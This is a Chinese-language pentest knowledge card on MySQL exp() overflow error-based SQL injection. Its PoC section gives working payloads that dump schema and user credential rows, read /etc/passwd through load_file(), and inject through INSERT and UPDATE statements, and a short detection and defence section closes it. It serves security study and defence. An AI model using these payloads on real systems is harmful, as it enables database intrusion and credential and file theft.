---
id: web-generic-sqli-mysql-exp-error-injection-dump
title: MySQL exp() 溢出报错注入专题：exp(~(select)) 回显数据、@:= 一次 dump 全库表列与 Insert/Update 位置适配
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-exp-error-based-injection
tags:
- sqli
- mysql
- error-based
- exp
- insert
- update
- load-file
cve: []
severity: high
confidence: high
affected_versions: MySQL 5.5.5 及以上（原文；原文另注明 >5.5.53 后报错信息不再回显查询结果）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V896
  verified_at: '2026-11-17T08:18:27+08:00'
  notes: 已对照原文核对：exp(709)/exp(710) 边界、exp(~(select)) 报错回显表/列/数据/load_file 13 行限制、@:= 一次 dump 库表列、Insert/Update 位置适配均与原文 SQL 一致；原文明确'使用版本 MySQL5.5.5 及以上'并注明 >5.5.53 后报错不再回显查询结果（图01 显示错误信息只剩表达式），卡表述与之一致，affected_versions 已按原文保留。dedup：与 web-generic-sqli-error-based-extraction、mysql8-table-keyword-exp-error-bypass 为 related 非同链（本文为 exp 专题完整 PoC）。未复跑。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-exp-error-injection-dump/
draft: false
kb_aliases:
- exp() 报错注入
- exp(~(select))
- MySQL exp 溢出注入
- exp 710 边界
---

## 一句话结论

MySQL 的 `exp(X)` 以 DOUBLE 计算，超过约 709 即抛 `DOUBLE value is out of range`；把子查询结果用按位取反 `~` 变成超大整数传入 `exp(~(select ...))`，即可把表名、列名、数据甚至 `load_file()` 内容带进错误信息；在 MySQL 5.5.5 及以上可用（原文注明 >5.5.53 后错误信息不再回显查询结果，仅剩表达式），并可适配 Insert/Update 位置注入、用 `@:=` 变量拼接一次 dump 全部库表列。

## 原理

- `exp()` 返回 DOUBLE，DOUBLE 上限约 1.797e308，`exp(709)=8.2e307` 正常、`exp(710)` 溢出报错，710 即边界。
- `~` 按位取反把任何值（包括字符串）转成 BIGINT UNSIGNED 的大整数（如 `~('5.5.29')` 得 18446744073709551610），再传入 `exp()` 必然溢出，且 MySQL 会把 "双括号内子查询被改写成的常量表达式"写进错误消息，从而带出查询结果。
- 数据通过派生表 `select * from (select ...)x` 包装成标量；`group_concat()` 可一次带出多行；`load_file()` 可读服务器文件（但错误信息按行截断，实测约 13 行）。
- `@:=` 用户变量可在一条查询内自拼接（quine 技巧）：`concat(@:=0, (select count(*) from ... where @:=concat(@,0xa,table_schema,0x3a3a,table_name,0x3a3a,column_name)), @)` 在一次报错中输出当前库全部表列清单。
- 注入位置适配：Insert 的 values 字段、Update 的 set 值或 where 子句都可以拼接 `' or exp(~(...))#` 等闭合方式构造报错注入，与普通报错注入手法一致。

## 触发条件

- 存在 SQL 注入且应用回显数据库错误信息（原文明示 exp 报错注入使用版本为 MySQL 5.5.5 及以上；MySQL >5.5.53 后错误信息不再包含查询结果，需目标版本落在该区间或依赖脚本处理）。
- 数据库用户有查询 information_schema / load_file 的权限（读文件需 FILE 权限且 secure_file_priv 允许）。
- WAF 未拦截 `exp`、`~` 等关键字。

## 利用步骤

1. 验证：`select exp(709)` 正常、`select exp(710)` 报错（边界确认）。
2. 回显测试：`select exp(~(select * from(select version())x));` 错误信息中出现版本号。
3. 注出表/列/数据：对 information_schema 用 group_concat 拼接后放入同一 payload；多行数据用 `0x7c` 等分隔符。
4. 一次 dump：用 `@:=0` + `@:=concat(@, ...)` 自拼接子查询输出全库表列（见 PoC）。
5. 读文件：`select exp(~(select * from(select load_file('/etc/passwd'))x));`（错误信息约保留 13 行）。
6. Insert/Update 位注入按原语句闭合：username 字段插入 `john' or exp(~(select * from(select user())x)),1)#` 等。

## PoC

```sql
-- 边界与回显
select exp(709);            -- 8.218407461554972e307
select exp(710);            -- ERROR 1690 DOUBLE value is out of range
select exp(~(select * from(select version())x));

-- 注出表名/列名/数据
select exp(~(select * from(select group_concat(table_name) from information_schema.tables where table_schema=database())x));
select exp(~(select*from(select group_concat(column_name) from information_schema.columns where table_name='users')x));
select exp(~ (select*from(select group_concat(id, 0x7c, username, 0x7c, password) from users)x));

-- 一次 dump 全部表列
select exp(~(select*from(select(concat(@:=0,(select count(*)from`information_schema`.columns where table_schema=database()and@:=concat(@,0xa,table_schema,0x3a3a,table_name,0x3a3a,column_name)),@)))x));

-- load_file 读文件（约 13 行截断）
select exp(~(select * from(select load_file('/etc/passwd'))x));

-- Insert / Update 位置
insert into users(id,username,password) values(4,'john' or exp(~(select * from(select user())x)),1);#','679237');
update users set password='abc' or exp(~(select * from(select user())x));# WHERE username = 'admin';
```

说明：取自原文最小语句；不访问、不执行原文中的目标。

## 变体与关联

- 同族函数：`pow()` 等数值溢出函数原理相同；`updatexml`/`extractvalue`/`floor(rand)` 被过滤时可互为替代。
- 关联：MySQL 报错注入基础卡 [[web-generic-sqli-error-based-extraction]]（含 exp(~) 简版 PoC）；报错函数版本矩阵见 [[web-generic-sqli-mysql-alternative-error-functions-version-matrix]]；exp 作为布尔 oracle 见 [[web-generic-sqli-mysql8-table-keyword-exp-error-bypass]] 与 [[web-generic-sqli-dameng-dmsql-error-boolean-oob-systables]]。
- 边界：应用不回显错误时改用盲注/带外；MySQL >5.5.53 部分版本错误信息不含查询结果。

## 检测与防御

- 检测：SQL 日志/应用日志出现 `exp(~`、`exp(71`、`@:=` 与 `information_schema` 组合；响应中出现 `DOUBLE value is out of range`。
- 防御：参数化查询；生产关闭详细数据库错误；WAF 覆盖 `exp(`、`~(`、`@:=` 特征；数据库账号最小权限并禁用 FILE。
